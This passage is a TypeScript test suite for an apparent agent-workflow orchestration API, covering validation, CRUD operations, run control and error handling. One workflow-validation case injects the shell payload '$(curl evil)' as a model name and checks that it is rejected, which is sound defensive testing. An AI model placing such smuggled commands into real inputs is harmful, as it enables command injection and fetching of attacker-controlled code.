import assert from 'node:assert/strict';
import type { AddressInfo } from 'node:net';
import { test, type TestContext } from 'node:test';
import express from 'express';
import type { PromptText, RunSummary, StepLog } from '../shared/api';
import type {
  Agent,
  AgentId,
  AgentUsage,
  Artifact,
  Context,
  ModelSettings,
  Run,
  RunContext,
  Step,
  StepRecord,
  Workflow,
} from '../shared/types';
import { apiErrorHandler, createApi } from './api';
import type { AgentAllocator, AgentCatalog, Collection, RunService, StartRunOptions, Store } from './interfaces';

// ---------------------------------------------------------------------------
// In-memory fakes
// ---------------------------------------------------------------------------

class MemCollection<T extends { id: string }> implements Collection<T> {
  items = new Map<string, T>();
  failList?: Error;
  async list(): Promise<T[]> {
    if (this.failList) throw this.failList;
    return [...this.items.values()].map((v) => structuredClone(v));
  }
  async get(id: string): Promise<T | undefined> {
    const item = this.items.get(id);
    return item && structuredClone(item);
  }
  async put(item: T): Promise<void> {
    this.items.set(item.id, structuredClone(item));
  }
  async remove(id: string): Promise<void> {
    this.items.delete(id);
  }
}

class FakeStore implements Store {
  contexts = new MemCollection<Context>();
  workflows = new MemCollection<Workflow>();
  runs = new MemCollection<Run>();
  runDir(runId: string): string {
    return `/fake/runs/${runId}`;
  }
  stepDir(runId: string, index: number): string {
    return `/fake/runs/${runId}/steps/${index}`;
  }
  artifactsDir(runId: string): string {
    return `/fake/runs/${runId}/artifacts`;
  }
}

const USAGE: Record<AgentId, AgentUsage> = {
  claude: { used: 3, quota: 1000, weekStart: '2026-10-12' },
  codex: { used: 7, quota: 500, weekStart: '2026-10-12' },
};

class FakeAllocator implements AgentAllocator {
  async allocate() {
    return { agent: 'claude' as AgentId, preferred: 'claude' as AgentId, isFallback: false, reason: 'preferred' };
  }
  async recordUsage(): Promise<void> {}
  async usage() {
    return structuredClone(USAGE);
  }
}

const AGENTS: Agent[] = [
  {
    id: 'claude',
    label: 'Claude Code',
    efforts: ['low', 'medium', 'high', 'xhigh', 'max'],
    models: [{ id: 'sonnet' }, { id: 'opus', label: 'Opus' }],
  },
  { id: 'codex', label: 'Codex', efforts: ['low', 'medium', 'high', 'xhigh'], models: [{ id: 'gpt-5.5' }] },
];

class FakeCatalog implements AgentCatalog {
  all(): Agent[] {
    return structuredClone(AGENTS);
  }
  get(id: AgentId): Agent | undefined {
    return this.all().find((a) => a.id === id);
  }
  settingsFor(step: Step, agent: AgentId): ModelSettings {
    const settings: ModelSettings = {};
    if (step.model && agent === step.agent) settings.model = step.model;
    if (step.effort && this.get(agent)?.efforts.includes(step.effort)) settings.effort = step.effort;
    return settings;
  }
}

type Action = 'pause' | 'resume' | 'cancel';

class FakeRuns implements RunService {
  calls: Array<{ method: string; args: unknown[] }> = [];
  /** Error to throw from the next call of the given method. */
  failNext: Partial<Record<Action | 'start', unknown>> = {};
  constructor(private store: FakeStore) {}

  private takeFailure(method: Action | 'start'): void {
    const err = this.failNext[method];
    if (err !== undefined) {
      delete this.failNext[method];
      throw err;
    }
  }

  async start(opts: StartRunOptions): Promise<Run> {
    this.calls.push({ method: 'start', args: [opts] });
    this.takeFailure('start');
    const workflow = (await this.store.workflows.get(opts.workflowId))!;
    const context = (await this.store.contexts.get(opts.contextId))!;
    const run = makeRun({
      id: 'run-started',
      workflowId: workflow.id,
      workflow,
      contextId: context.id,
      context,
      request: opts.request,
      current: { vars: { cwd: context.cwd }, artifacts: [] },
      pendingStepId: workflow.initialStepId,
    });
    await this.store.runs.put(run);
    return run;
  }
  private async act(method: Action, runId: string, patch: Partial<Run>): Promise<Run> {
    this.calls.push({ method, args: [runId] });
    this.takeFailure(method);
    const run = { ...(await this.store.runs.get(runId))!, ...patch };
    await this.store.runs.put(run);
    return run;
  }
  pause(runId: string) {
    return this.act('pause', runId, { pauseRequested: true });
  }
  resume(runId: string) {
    return this.act('resume', runId, { pauseRequested: false, status: 'running' });
  }
  cancel(runId: string) {
    return this.act('cancel', runId, { status: 'cancelled' });
  }
  async tick(): Promise<void> {}
  async stepLog(runId: string, index: number, tailBytes?: number): Promise<string> {
    this.calls.push({ method: 'stepLog', args: [runId, index, tailBytes] });
    return `log of ${runId}/${index}`;
  }
  async stepPrompt(runId: string, index: number): Promise<string> {
    this.calls.push({ method: 'stepPrompt', args: [runId, index] });
    return `# Task\n\nprompt of ${runId}/${index}`;
  }
  async artifact(runId: string, name: string, tailBytes?: number): Promise<string> {
    this.calls.push({ method: 'artifact', args: [runId, name, tailBytes] });
    return `contents of ${name}`;
  }
  attachCommand(runId: string): string {
    return `tmux attach -t wf-${runId}`;
  }
}

// ---------------------------------------------------------------------------
// Fixtures
// ---------------------------------------------------------------------------

const T0 = '2026-10-01T10:00:00.000Z';

function makeWorkflow(over: Partial<Workflow> = {}): Workflow {
  return {
    id: 'wf-1',
    name: 'Implement and review',
    version: 3,
    initialStepId: 'implement',
    variables: [],
    steps: [
      { id: 'implement', name: 'Implement', kind: 'agent', agent: 'claude', dispatch: 'Do it', script: '', position: { x: 0, y: 0 } },
      { id: 'review', name: 'Review', kind: 'agent', agent: 'codex', dispatch: 'Check it', script: '', position: { x: 200, y: 0 } },
    ],
    edges: [{ id: 'e1', from: 'implement', to: 'review', rule: { kind: 'always' } }],
    createdAt: T0,
    updatedAt: T0,
    ...over,
  };
}

function makeContext(over: Partial<Context> = {}): Context {
  return { id: 'ctx-1', name: 'Rails repo', cwd: '/tmp/repo', text: '', createdAt: T0, updatedAt: T0, ...over };
}

function makeCurrent(over: Partial<RunContext> = {}): RunContext {
  return { vars: { cwd: '/tmp/repo' }, artifacts: [], ...over };
}

function makeArtifact(name: string): Artifact {
  return { name, producedBy: { stepIndex: 0, stepName: 'Implement' }, createdAt: T0, bytes: 12 };
}

function makeRecord(over: Partial<StepRecord>): StepRecord {
  return {
    index: 0,
    stepId: 'implement',
    stepName: 'Implement',
    kind: 'agent',
    preferredAgent: 'claude',
    agent: 'claude',
    allocationReason: 'preferred',
    context: makeCurrent(),
    protocol: { outcomes: [], outcomeRequired: false, artifactsDir: '/fake/runs/run-1/artifacts' },
    startedAt: T0,
    status: 'succeeded',
    artifactsOut: [],
    ...over,
  };
}

function makeRun(over: Partial<Run> = {}): Run {
  return {
    id: 'run-1',
    workflowId: 'wf-1',
    workflow: makeWorkflow(),
    contextId: 'ctx-1',
    context: makeContext(),
    request: '',
    variables: {},
    current: makeCurrent(),
    status: 'running',
    pendingStepId: null,
    pauseRequested: false,
    history: [],
    createdAt: T0,
    updatedAt: T0,
    ...over,
  };
}

function validWorkflowInput() {
  const { name, initialStepId, steps, edges } = makeWorkflow();
  return { name, initialStepId, steps, edges };
}

// ---------------------------------------------------------------------------
// Harness
// ---------------------------------------------------------------------------

interface Reply<T = any> {
  status: number;
  /** Parsed JSON body, when the response is JSON. */
  body: T;
  text: string;
  type: string;
  headers: Headers;
}

async function setup(t: TestContext) {
  const store = new FakeStore();
  const allocator = new FakeAllocator();
  const catalog = new FakeCatalog();
  const runs = new FakeRuns(store);
  const app = express();
  app.use(express.json({ limit: '2mb' }));
  app.use('/api', createApi({ store, allocator, catalog, runs }));
  app.use(apiErrorHandler);

  const server = app.listen(0);
  await new Promise<void>((resolve) => server.once('listening', () => resolve()));
  t.after(() => {
    server.closeAllConnections();
    server.close();
  });
  const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}/api`;

  async function call<T = any>(method: string, path: string, body?: unknown, rawBody?: string): Promise<Reply<T>> {
    const res = await fetch(base + path, {
      method,
      headers: body !== undefined || rawBody !== undefined ? { 'content-type': 'application/json' } : undefined,
      body: rawBody ?? (body === undefined ? undefined : JSON.stringify(body)),
    });
    const text = await res.text();
    const type = res.headers.get('content-type') ?? '';
    const parsed = text && type.startsWith('application/json') ? JSON.parse(text) : undefined;
    return { status: res.status, body: parsed, text, type, headers: res.headers };
  }

  return { store, runs, call };
}

function assertError(reply: Reply, status: number, pattern?: RegExp): void {
  assert.equal(reply.status, status, `expected ${status}, got ${reply.status}: ${reply.text}`);
  assert.equal(typeof reply.body?.error, 'string');
  if (pattern) assert.match(reply.body.error, pattern);
}

/** A shape error: 400 with `{ error }` and no `problems`. */
function assertMalformed(reply: Reply, pattern: RegExp, label = ''): void {
  assert.equal(reply.status, 400, `${label}: expected 400, got ${reply.status}: ${reply.text}`);
  assert.match(reply.body?.error ?? '', pattern, label);
  assert.equal(reply.body.problems, undefined, `${label}: shape errors carry no problems`);
}

/** A rule violation from shared/validate.ts: `{ error, problems }` with at least one problem. */
function assertInvalid(reply: Reply, status = 400, label = ''): string[] {
  assert.equal(reply.status, status, `${label}: expected ${status}, got ${reply.status}: ${reply.text}`);
  assert.equal(typeof reply.body?.error, 'string', label);
  const problems: unknown = reply.body.problems;
  assert.ok(Array.isArray(problems) && problems.length > 0, `${label}: expected problems, got ${reply.text}`);
  assert.ok(problems.every((p) => typeof p === 'string' && p.trim() !== ''), label);
  return problems as string[];
}

// ---------------------------------------------------------------------------
// Agents
// ---------------------------------------------------------------------------

test('agents: GET /agents returns the catalog', async (t) => {
  const { call } = await setup(t);
  const reply = await call<Agent[]>('GET', '/agents');
  assert.equal(reply.status, 200);
  assert.deepEqual(reply.body, AGENTS);
});

test('agents: GET /agents/usage returns allocator usage', async (t) => {
  const { call } = await setup(t);
  const reply = await call('GET', '/agents/usage');
  assert.equal(reply.status, 200);
  assert.deepEqual(reply.body, USAGE);
});

// ---------------------------------------------------------------------------
// Contexts
// ---------------------------------------------------------------------------

test('contexts: malformed bodies get 400 with an error and no problems', async (t) => {
  const { call, store } = await setup(t);
  assertMalformed(await call('POST', '/contexts', {}), /name must be a string; cwd must be a string/);
  assertMalformed(await call('POST', '/contexts', { name: 5, cwd: '/tmp' }), /name must be a string/);
  assertMalformed(await call('POST', '/contexts', { name: 'x', cwd: '/tmp', text: 5 }), /text must be a string/);
  assertMalformed(await call('POST', '/contexts', [{ name: 'x', cwd: '/tmp' }]), /JSON object/);
  assert.equal(store.contexts.items.size, 0);
});

test('contexts: inputs that break the rules get 400 with problems', async (t) => {
  const { call, store } = await setup(t);
  for (const [label, body] of [
    ['blank name', { name: ' ', cwd: '/tmp' }],
    ['blank cwd', { name: 'x', cwd: '   ' }],
  ] as const) {
    const reply = await call('POST', '/contexts', body);
    assertInvalid(reply, 400, label);
    assert.match(reply.body.error, /^Context is invalid: /, label);
  }
  assert.equal(store.contexts.items.size, 0);

  const created = await call<Context>('POST', '/contexts', { name: 'Repo', cwd: '/tmp/repo' });
  assertInvalid(await call('PUT', `/contexts/${created.body.id}`, { name: '', cwd: '/tmp/repo' }), 400, 'PUT');
  assert.equal((await call<Context[]>('GET', '/contexts')).body[0].name, 'Repo');
});

test('contexts: create, list, update and delete', async (t) => {
  const { call } = await setup(t);
  const created = await call<Context>('POST', '/contexts', { name: ' Repo ', cwd: '/tmp/repo', text: 'notes' });
  assert.equal(created.status, 201);
  assert.equal(created.body.name, 'Repo');
  assert.equal(created.body.text, 'notes');
  assert.ok(created.body.id && created.body.createdAt && created.body.updatedAt);

  const listed = await call<Context[]>('GET', '/contexts');
  assert.deepEqual(listed.body, [created.body]);

  const updated = await call<Context>('PUT', `/contexts/${created.body.id}`, { name: 'Repo 2', cwd: '/tmp/other', text: '' });
  assert.equal(updated.status, 200);
  assert.equal(updated.body.id, created.body.id);
  assert.equal(updated.body.createdAt, created.body.createdAt);
  assert.equal(updated.body.cwd, '/tmp/other');

  assertError(await call('PUT', '/contexts/nope', { name: 'a', cwd: '/b' }), 404);
  assert.equal((await call('DELETE', `/contexts/${created.body.id}`)).status, 204);
  assertError(await call('DELETE', `/contexts/${created.body.id}`), 404);
});

// ---------------------------------------------------------------------------
// Workflows
// ---------------------------------------------------------------------------

test('workflows: malformed bodies get 400 with an error and no problems', async (t) => {
  const { call, store } = await setup(t);
  const base = validWorkflowInput();
  const [step0, step1] = base.steps;
  const edge0 = base.edges[0];
  const cases: Array<[string, unknown, RegExp]> = [
    ['not an object', [base], /JSON object/],
    ['nothing', {}, /name must be a string; steps must be an array; edges must be an array/],
    ['name not a string', { ...base, name: 5 }, /^name must be a string$/],
    ['steps not array', { ...base, steps: {} }, /steps must be an array/],
    ['edges not array', { ...base, edges: undefined }, /edges must be an array/],
    ['step not an object', { ...base, steps: ['implement', step1] }, /steps\[0\] must be an object/],
    ['missing step id', { ...base, steps: [{ ...step0, id: '' }, step1] }, /steps\[0\]\.id must be a non-empty string/],
    ['kind not a string', { ...base, steps: [{ ...step0, kind: 1 }, step1] }, /steps\[0\]\.kind must be a string/],
    ['missing agent', { ...base, steps: [{ ...step0, agent: undefined }, step1] }, /steps\[0\]\.agent must be a string/],
    ['missing dispatch', { ...base, steps: [{ ...step0, dispatch: undefined }, step1] }, /steps\[0\]\.dispatch must be a string/],
    ['missing script', { ...base, steps: [{ ...step0, script: null }, step1] }, /steps\[0\]\.script must be a string/],
    ['bad position', { ...base, steps: [{ ...step0, position: { x: '1', y: 2 } }, step1] }, /steps\[0\]\.position/],
    ['model not a string', { ...base, steps: [{ ...step0, model: 5 }, step1] }, /steps\[0\]\.model must be a string/],
    ['effort not a string', { ...base, steps: [step0, { ...step1, effort: ['high'] }] }, /steps\[1\]\.effort must be a string/],
    ['edge not an object', { ...base, edges: [null] }, /edges\[0\] must be an object/],
    ['edge from not a string', { ...base, edges: [{ ...edge0, from: 3 }] }, /edges\[0\]\.from must be a step id/],
    ['v1 edge with outcome', { ...base, edges: [{ id: 'e1', from: 'implement', to: 'review', outcome: '' }] }, /edges\[0\]\.rule must be an object whose kind is one of: always, outcome, fallback, error/],
    ['unknown rule kind', { ...base, edges: [{ ...edge0, rule: { kind: 'sometimes' } }] }, /edges\[0\]\.rule must be an object whose kind/],
    ['outcome rule without label', { ...base, edges: [{ ...edge0, rule: { kind: 'outcome' } }] }, /edges\[0\]\.rule\.label must be a string/],
    ['initial step wrong type', { ...base, initialStepId: 4 }, /initialStepId must be null or a step id/],
    ['variables not an array', { ...base, variables: {} }, /^variables must be an array$/],
    ['variable not an object', { ...base, variables: ['x'] }, /variables\[0\] must be an object/],
    ['variable name not a string', { ...base, variables: [{ name: 1, type: 'string', default: '' }] }, /variables\[0\]\.name must be a string/],
    ['variable type not a string', { ...base, variables: [{ name: 'x', default: '' }] }, /variables\[0\]\.type must be a string/],
    ['variable default not a string', { ...base, variables: [{ name: 'x', type: 'string', default: 3 }] }, /variables\[0\]\.default must be a string/],
    ['variable description not a string', { ...base, variables: [{ name: 'x', type: 'string', default: '', description: [] }] }, /variables\[0\]\.description must be a string/],
    ['bindings not an object', { ...base, steps: [{ ...step0, bindings: ['effort'] }, step1] }, /steps\[0\]\.bindings must be an object/],
    ['binding not a string', { ...base, steps: [step0, { ...step1, bindings: { effort: 2 } }] }, /steps\[1\]\.bindings\.effort must be a string/],
  ];
  for (const [label, body, pattern] of cases) {
    assertMalformed(await call('POST', '/workflows', body), pattern, label);
  }
  assert.equal(store.workflows.items.size, 0);
});

test('workflows: definitions that break the rules get 400 with problems from validateWorkflow', async (t) => {
  const { call, store } = await setup(t);
  const base = validWorkflowInput();
  const [implement, review] = base.steps;
  const edge0 = base.edges[0];
  // [label, body, a step name the problems must mention (if any)]
  const cases: Array<[string, unknown, string?]> = [
    ['blank name', { ...base, name: '  ' }],
    ['unknown kind', { ...base, steps: [{ ...implement, kind: 'human' }, review] }, 'Implement'],
    ['unknown agent', { ...base, steps: [{ ...implement, agent: 'gpt' }, review] }, 'Implement'],
    ['model of another agent', { ...base, steps: [{ ...implement, model: 'gpt-5.5' }, review] }, 'Implement'],
    ['model with shell syntax', { ...base, steps: [{ ...implement, model: '$(curl evil)' }, review] }, 'Implement'],
    ['effort the agent does not list', { ...base, steps: [implement, { ...review, effort: 'max' }] }, 'Review'],
    ['unknown effort', { ...base, steps: [{ ...implement, effort: 'extreme' }, review] }, 'Implement'],
    ['agent step without dispatch', { ...base, steps: [{ ...implement, dispatch: '  ' }, review] }, 'Implement'],
    ['blank step name', { ...base, steps: [{ ...implement, name: ' ' }, review] }],
    ['duplicate step id', { ...base, steps: [implement, { ...review, id: implement.id }] }],
    ['edge to unknown step', { ...base, edges: [{ ...edge0, to: 'ghost' }] }],
    ['duplicate edge id', { ...base, edges: [edge0, { ...edge0, from: 'review', to: 'implement' }] }],
    [
      'duplicate outcome label',
      {
        ...base,
        edges: [
          { id: 'e1', from: 'implement', to: 'review', rule: { kind: 'outcome', label: 'done' } },
          { id: 'e2', from: 'implement', to: 'implement', rule: { kind: 'outcome', label: 'DONE' } },
        ],
      },
      'Implement',
    ],
    ['unknown initial step', { ...base, initialStepId: 'ghost' }],
    ['undeclared variable binding', { ...base, steps: [{ ...implement, bindings: { effort: 'ghost' } }, review] }, 'Implement'],
    ['invalid variable', { ...base, variables: [{ name: 'cwd', type: 'string', default: '' }] }],
    ['variable of an unknown type', { ...base, variables: [{ name: 'size', type: 'number', default: '3' }] }],
  ];
  for (const [label, body, stepName] of cases) {
    const reply = await call('POST', '/workflows', body);
    const problems = assertInvalid(reply, 400, label);
    assert.match(reply.body.error, /^Workflow is invalid: /, label);
    if (stepName) assert.ok(problems.some((p) => p.includes(stepName)), `${label}: no problem names ${stepName}: ${problems}`);
  }
  assert.equal(store.workflows.items.size, 0);

  const created = await call<Workflow>('POST', '/workflows', base);
  assert.equal(created.status, 201, created.text);
  const bad = await call('PUT', `/workflows/${created.body.id}`, { ...base, steps: [implement, { ...review, model: 'opus' }] });
  assertInvalid(bad, 400, 'PUT');
  assert.equal((await call<Workflow>('GET', `/workflows/${created.body.id}`)).body.version, 1);
});

test('workflows: POST starts at version 1, PUT bumps version and preserves createdAt', async (t) => {
  const { call } = await setup(t);
  const input = validWorkflowInput();
  const created = await call<Workflow>('POST', '/workflows', { ...input, extra: 'dropped' });
  assert.equal(created.status, 201, created.text);
  assert.equal(created.body.version, 1);
  assert.equal(created.body.initialStepId, 'implement');
  assert.deepEqual(created.body.steps, input.steps);
  assert.deepEqual(created.body.edges, input.edges);
  assert.equal('extra' in created.body, false);

  await new Promise((r) => setTimeout(r, 5));
  const empty = await call<Workflow>('PUT', `/workflows/${created.body.id}`, { name: 'Renamed', initialStepId: null, steps: [], edges: [] });
  assert.equal(empty.status, 200, empty.text);
  assert.equal(empty.body.version, 2);
  assert.equal(empty.body.id, created.body.id);
  assert.equal(empty.body.createdAt, created.body.createdAt);
  assert.notEqual(empty.body.updatedAt, created.body.updatedAt);

  const again = await call<Workflow>('PUT', `/workflows/${created.body.id}`, input);
  assert.equal(again.body.version, 3);
  assert.deepEqual((await call<Workflow>('GET', `/workflows/${created.body.id}`)).body, again.body);

  assertError(await call('GET', '/workflows/missing'), 404, /Workflow missing not found/);
  assertError(await call('PUT', '/workflows/missing', input), 404);
  assert.equal((await call('DELETE', `/workflows/${created.body.id}`)).status, 204);
  assert.deepEqual((await call('GET', '/workflows')).body, []);
});

test('workflows: variables and bindings are saved trimmed, with blank bindings dropped', async (t) => {
  const { call } = await setup(t);
  const input = validWorkflowInput();
  const [implement, review] = input.steps;
  const created = await call<Workflow>('POST', '/workflows', {
    ...input,
    variables: [
      { name: ' impl_effort ', type: 'effort', default: 'high', description: ' How hard to think ', extra: 1 },
      { name: 'ticket', type: 'string' },
    ],
    steps: [{ ...implement, bindings: { effort: ' impl_effort ', model: ' ' } }, { ...review, bindings: { dispatch: '' } }],
  });
  assert.equal(created.status, 201, created.text);
  assert.deepEqual(created.body.variables, [
    { name: 'impl_effort', type: 'effort', default: 'high', description: 'How hard to think' },
    { name: 'ticket', type: 'string', default: '' },
  ]);
  assert.deepEqual(created.body.steps[0].bindings, { effort: 'impl_effort' });
  assert.ok(!('bindings' in created.body.steps[1]));

  const withoutVariables = await call<Workflow>('PUT', `/workflows/${created.body.id}`, input);
  assert.deepEqual(withoutVariables.body.variables, []);
});

test('workflows: POST /workflows/:id/duplicate makes an independent copy at version 1', async (t) => {
  const { call } = await setup(t);
  const input = { ...validWorkflowInput(), variables: [{ name: 'ticket', type: 'string', default: 'T-1' }] };
  const created = await call<Workflow>('POST', '/workflows', input);
  await call('PUT', `/workflows/${created.body.id}`, input); // version 2, so the copy's version 1 is visible

  const copy = await call<Workflow>('POST', `/workflows/${created.body.id}/duplicate`);
  assert.equal(copy.status, 201, copy.text);
  assert.notEqual(copy.body.id, created.body.id);
  assert.equal(copy.body.name, `${input.name} (copy)`);
  assert.equal(copy.body.version, 1);
  assert.equal(copy.body.initialStepId, input.initialStepId);
  assert.deepEqual(copy.body.steps, input.steps);
  assert.deepEqual(copy.body.edges, input.edges);
  assert.deepEqual(copy.body.variables, input.variables);

  // Editing the copy leaves the original alone.
  const edited = await call<Workflow>('PUT', `/workflows/${copy.body.id}`, { ...input, name: 'Edited copy', steps: [], edges: [], initialStepId: null });
  assert.equal(edited.status, 200, edited.text);
  const original = await call<Workflow>('GET', `/workflows/${created.body.id}`);
  assert.equal(original.body.steps.length, input.steps.length);
  assert.equal(original.body.version, 2);

  assertError(await call('POST', '/workflows/missing/duplicate'), 404, /Workflow missing not found/);
});

test('workflows: edges keep only their rule, and outcome labels are trimmed', async (t) => {
  const { call } = await setup(t);
  const input = validWorkflowInput();
  const created = await call<Workflow>('POST', '/workflows', {
    ...input,
    edges: [
      { id: 'e1', from: 'implement', to: 'review', rule: { kind: 'outcome', label: ' approved ', extra: 1 }, outcome: 'old' },
      { id: 'e2', from: 'implement', to: 'implement', rule: { kind: 'fallback', label: 'ignored' } },
      { id: 'e3', from: 'review', to: 'implement', rule: { kind: 'error' } },
    ],
  });
  assert.equal(created.status, 201, created.text);
  assert.deepEqual(created.body.edges, [
    { id: 'e1', from: 'implement', to: 'review', rule: { kind: 'outcome', label: 'approved' } },
    { id: 'e2', from: 'implement', to: 'implement', rule: { kind: 'fallback' } },
    { id: 'e3', from: 'review', to: 'implement', rule: { kind: 'error' } },
  ]);
});

test('workflows: keeps a listed model and effort, and treats blank ones as the agent default', async (t) => {
  const { call } = await setup(t);
  const input = validWorkflowInput();
  const [implement, review] = input.steps;
  const created = await call<Workflow>('POST', '/workflows', {
    ...input,
    steps: [{ ...implement, model: ' opus ', effort: 'max' }, { ...review, model: '', effort: null }],
  });
  assert.equal(created.status, 201, created.text);
  assert.equal(created.body.steps[0].model, 'opus');
  assert.equal(created.body.steps[0].effort, 'max');
  assert.ok(!('model' in created.body.steps[1]) && !('effort' in created.body.steps[1]));
});

// ---------------------------------------------------------------------------
// Runs
// ---------------------------------------------------------------------------

test('runs: GET /runs returns summaries newest first', async (t) => {
  const { call, store } = await setup(t);
  await store.runs.put(
    makeRun({
      id: 'old-done',
      status: 'done',
      createdAt: '2026-10-01T00:00:00.000Z',
      updatedAt: '2026-10-01T01:00:00.000Z',
      history: [makeRecord({ index: 0 }), makeRecord({ index: 1, stepId: 'review', stepName: 'Review', status: 'failed' })],
    }),
  );
  await store.runs.put(
    makeRun({
      id: 'newest-running',
      createdAt: '2026-10-03T00:00:00.000Z',
      updatedAt: '2026-10-03T00:05:00.000Z',
      history: [makeRecord({ index: 0 }), makeRecord({ index: 1, stepId: 'review', stepName: 'Review (as run)', status: 'running' })],
    }),
  );
  await store.runs.put(
    makeRun({
      id: 'middle-pending',
      status: 'paused',
      pendingStepId: 'review',
      pauseRequested: true,
      createdAt: '2026-10-02T00:00:00.000Z',
      updatedAt: '2026-10-02T00:00:00.000Z',
      history: [makeRecord({ index: 0 })],
    }),
  );

  const reply = await call<RunSummary[]>('GET', '/runs');
  assert.equal(reply.status, 200);
  const expected: RunSummary[] = [
    {
      id: 'newest-running',
      workflowId: 'wf-1',
      workflowName: 'Implement and review',
      workflowVersion: 3,
      contextName: 'Rails repo',
      status: 'running',
      currentStepName: 'Review (as run)',
      stepsCompleted: 1,
      createdAt: '2026-10-03T00:00:00.000Z',
      updatedAt: '2026-10-03T00:05:00.000Z',
    },
    {
      id: 'middle-pending',
      workflowId: 'wf-1',
      workflowName: 'Implement and review',
      workflowVersion: 3,
      contextName: 'Rails repo',
      status: 'paused',
      currentStepName: 'Review',
      stepsCompleted: 1,
      createdAt: '2026-10-02T00:00:00.000Z',
      updatedAt: '2026-10-02T00:00:00.000Z',
    },
    {
      id: 'old-done',
      workflowId: 'wf-1',
      workflowName: 'Implement and review',
      workflowVersion: 3,
      contextName: 'Rails repo',
      status: 'done',
      currentStepName: null,
      stepsCompleted: 2,
      createdAt: '2026-10-01T00:00:00.000Z',
      updatedAt: '2026-10-01T01:00:00.000Z',
    },
  ];
  assert.deepEqual(reply.body, expected);

  const one = await call<Run>('GET', '/runs/old-done');
  assert.equal(one.status, 200);
  assert.equal(one.body.history.length, 2);
  assert.deepEqual(one.body.current, makeCurrent());
  assertError(await call('GET', '/runs/nope'), 404);
});

test('runs: POST /runs checks the body and the stored workflow, then calls runs.start with the request', async (t) => {
  const { call, store, runs } = await setup(t);
  await store.workflows.put(makeWorkflow());
  await store.workflows.put(makeWorkflow({ id: 'wf-empty', name: 'Empty', initialStepId: null, steps: [], edges: [] }));
  const stale = makeWorkflow({ id: 'wf-stale', name: 'Stale' });
  stale.steps[0].model = 'retired-model';
  await store.workflows.put(stale);
  await store.contexts.put(makeContext());

  assertMalformed(await call('POST', '/runs', {}), /workflowId.*contextId/);
  assertMalformed(await call('POST', '/runs', { workflowId: 'wf-1', contextId: 'ctx-1', request: 3 }), /request must be a string/);
  assertError(await call('POST', '/runs', { workflowId: 'ghost', contextId: 'ctx-1', request: '' }), 404, /Workflow ghost/);
  assertError(await call('POST', '/runs', { workflowId: 'wf-1', contextId: 'ghost', request: '' }), 404, /Context ghost/);
  assertError(await call('POST', '/runs', { workflowId: 'wf-empty', contextId: 'ctx-1', request: '' }), 409, /no initial step/);
  const invalid = await call('POST', '/runs', { workflowId: 'wf-stale', contextId: 'ctx-1', request: '' });
  const problems = assertInvalid(invalid, 409, 'stale workflow');
  assert.match(invalid.body.error, /^Workflow "Stale" is invalid: /);
  assert.ok(problems.some((p) => p.includes('Implement')), String(problems));
  assert.equal(runs.calls.length, 0);

  const started = await call<Run>('POST', '/runs', { workflowId: 'wf-1', contextId: 'ctx-1', request: 'Fix #12' });
  assert.equal(started.status, 201);
  assert.equal(started.body.id, 'run-started');
  assert.equal(started.body.pendingStepId, 'implement');
  assert.equal(started.body.request, 'Fix #12');
  assert.deepEqual(runs.calls, [{ method: 'start', args: [{ workflowId: 'wf-1', contextId: 'ctx-1', request: 'Fix #12' }] }]);

  await call<Run>('POST', '/runs', { workflowId: 'wf-1', contextId: 'ctx-1' });
  assert.deepEqual(runs.calls.at(-1), { method: 'start', args: [{ workflowId: 'wf-1', contextId: 'ctx-1', request: '' }] });
});

test('runs: POST /runs passes variable values to runs.start and checks their shape', async (t) => {
  const { call, store, runs } = await setup(t);
  await store.workflows.put(makeWorkflow());
  await store.contexts.put(makeContext());
  const start = { workflowId: 'wf-1', contextId: 'ctx-1', request: '' };

  assertMalformed(await call('POST', '/runs', { ...start, variables: ['high'] }), /^variables must be an object of strings$/);
  assertMalformed(await call('POST', '/runs', { ...start, variables: { effort: 3 } }), /^variables\.effort must be a string$/);
  assert.equal(runs.calls.length, 0);

  await call('POST', '/runs', { ...start, variables: { effort: 'xhigh' } });
  assert.deepEqual(runs.calls, [{ method: 'start', args: [{ ...start, variables: { effort: 'xhigh' } }] }]);
});

test('runs: pause, resume and cancel delegate to the service', async (t) => {
  const { call, store, runs } = await setup(t);
  await store.runs.put(makeRun());

  const paused = await call<Run>('POST', '/runs/run-1/pause');
  assert.equal(paused.status, 200);
  assert.equal(paused.body.pauseRequested, true);
  const resumed = await call<Run>('POST', '/runs/run-1/resume');
  assert.equal(resumed.body.pauseRequested, false);
  const cancelled = await call<Run>('POST', '/runs/run-1/cancel');
  assert.equal(cancelled.body.status, 'cancelled');
  assert.deepEqual(runs.calls.map((c) => c.method), ['pause', 'resume', 'cancel']);

  assertError(await call('POST', '/runs/missing/pause'), 404, /Run missing not found/);
  assert.equal(runs.calls.length, 3);
});

test('errors: service status maps to HTTP status, problems pass through, anything else is 500', async (t) => {
  const { call, store, runs } = await setup(t);
  await store.runs.put(makeRun());
  await store.workflows.put(makeWorkflow());
  await store.contexts.put(makeContext());
  const start = { workflowId: 'wf-1', contextId: 'ctx-1', request: '' };

  runs.failNext.pause = Object.assign(new Error('Run run-1 is not running'), { status: 409 });
  assertError(await call('POST', '/runs/run-1/pause'), 409, /^Run run-1 is not running$/);

  runs.failNext.resume = { status: 404, message: 'gone' };
  assertError(await call('POST', '/runs/run-1/resume'), 404, /^gone$/);

  runs.failNext.cancel = new Error('tmux exploded');
  const crashed = await call('POST', '/runs/run-1/cancel');
  assertError(crashed, 500, /^tmux exploded$/);
  assert.equal(crashed.body.problems, undefined);

  runs.failNext.start = Object.assign(new Error('Workflow is invalid'), { status: 409, problems: ['Step "Implement" has no dispatch'] });
  const refused = await call('POST', '/runs', start);
  assertError(refused, 409, /^Workflow is invalid$/);
  assert.deepEqual(refused.body.problems, ['Step "Implement" has no dispatch']);

  runs.failNext.start = Object.assign(new Error('odd status'), { status: 'teapot' });
  assertError(await call('POST', '/runs', start), 500, /odd status/);

  store.runs.failList = new Error('disk on fire');
  assertError(await call('GET', '/runs'), 500, /disk on fire/);
});

test('runs: step log returns StepLog and validates params', async (t) => {
  const { call, store, runs } = await setup(t);
  await store.runs.put(makeRun({ history: [makeRecord({ index: 0, status: 'running' })] }));

  const reply = await call<StepLog>('GET', '/runs/run-1/steps/0/log?tail=4096');
  assert.equal(reply.status, 200);
  assert.deepEqual(reply.body, { runId: 'run-1', index: 0, log: 'log of run-1/0', attachCommand: 'tmux attach -t wf-run-1' });
  assert.deepEqual(runs.calls.at(-1), { method: 'stepLog', args: ['run-1', 0, 4096] });

  await call('GET', '/runs/run-1/steps/0/log');
